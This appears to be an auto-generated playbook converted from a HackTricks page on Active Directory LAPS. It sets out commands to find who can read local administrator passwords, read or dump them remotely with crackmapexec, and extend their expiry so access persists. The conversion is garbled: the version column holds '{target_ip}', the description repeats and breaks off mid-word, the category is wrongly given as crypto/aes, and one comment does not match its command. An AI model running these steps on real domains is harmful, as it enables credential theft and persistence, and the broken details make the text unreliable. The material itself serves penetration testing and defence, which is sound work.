# LAPS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-710B0D2D776F6BC5`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/laps.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/laps.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

Local Administrator Password Solution (LAPS) is a tool used for managing a system where administrator passwords, which are unique, randomized, and frequently changed, are applied to domain-joined computers. These passwords are stored securely within Active Directory and are only accessible to users who have been granted permission through Access Control Lists (ACLs). The security of the password transmissions from the client to the server is ensured by the use of Kerberos version 5 and Advanced Encryption Standard (AES). In the domain's computer objects, the implementation of LAPS results in the addition of two new attributes: ms-mcs-AdmPwd and ms-mcs-AdmPwdExpirationTime. These attributes s

## Concept

Local Administrator Password Solution (LAPS) is a tool used for managing a system where administrator passwords, which are unique, randomized, and frequently changed, are applied to domain-joined computers. These passwords are stored securely within Active Directory and are only accessible to users who have been granted permission through Access Control Lists (ACLs). The security of the password transmissions from the client to the server is ensured by the use of Kerberos version 5 and Advanced Encryption Standard (AES). In the domain's computer objects, the implementation of LAPS results in the addition of two new attributes: ms-mcs-AdmPwd and ms-mcs-AdmPwdExpirationTime. These attributes s

## Objective

Reproduce the documented solution for LAPS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- LAPS Password Access
- LAPS Password Access (command 2)
- LAPSToolkit
- Dumping LAPS Passwords With Crackmapexec

## Tools

file, crackmapexec

## Phases

### analysis: LAPS Password Access

You could download the raw LAPS policy from \\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol and then use Parse-PolFile from the GPRegistryPolicyParser package can be used to convert this file into human-readable format. Moreover, the native LAPS PowerShell cmdlets can be used if they're installed on a machine we have access to: PowerView can also be used to find out who can read the password and read it:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          {target_ip}    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 {target_ip}    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  {target_ip}    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              {target_ip}    AdmPwd.PS

# List who can read LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### analysis: LAPS Password Access (command 2)

You could download the raw LAPS policy from \\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol and then use Parse-PolFile from the GPRegistryPolicyParser package can be used to convert this file into human-readable format. Moreover, the native LAPS PowerShell cmdlets can be used if they're installed on a machine we have access to: PowerView can also be used to find out who can read the password and read it:

```bash
# Find the principals that have ReadPropery on ms-Mcs-AdmPwd
Get-AdmPwdPassword -ComputerName wkstn-2 | fl

# Read the password
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd
```

### analysis: LAPSToolkit

The LAPSToolkit facilitates the enumeration of LAPS this with several functions.\ One is parsing ExtendedRights for all computers with LAPS enabled. This will show groups specifically delegated to read LAPS passwords, which are often users in protected groups.\ An account that has joined a computer to a domain receives All Extended Rights over that host, and this right gives the account the ability to read passwords. Enumeration may show a user account that can read the LAPS password on a host.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expirations time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

**Expected:** show groups specifically delegated to read LAPS passwords, which are often users in protected groups.

### exfiltration: **Dumping LAPS Passwords With Crackmapexec**

If there is no access to a powershell you can abuse this privilege remotely through LDAP by using

```bash
crackmapexec ldap {target_ip} -u user -p password --kdcHost {target_ip} -M laps
```

### analysis: **Expiration Date**

Once admin, it's possible to obtain the passwords and prevent a machine from updating its password by setting the expiration date into the future. {% hint style="warning" %} The password will still reset if an admin uses the Reset-AdmPwdPassword cmdlet; or if Do not allow password expiration time longer than required by policy is enabled in the LAPS GPO. {% endhint %}

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## It's needed SYSTEM on the computer
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/laps.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/laps.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
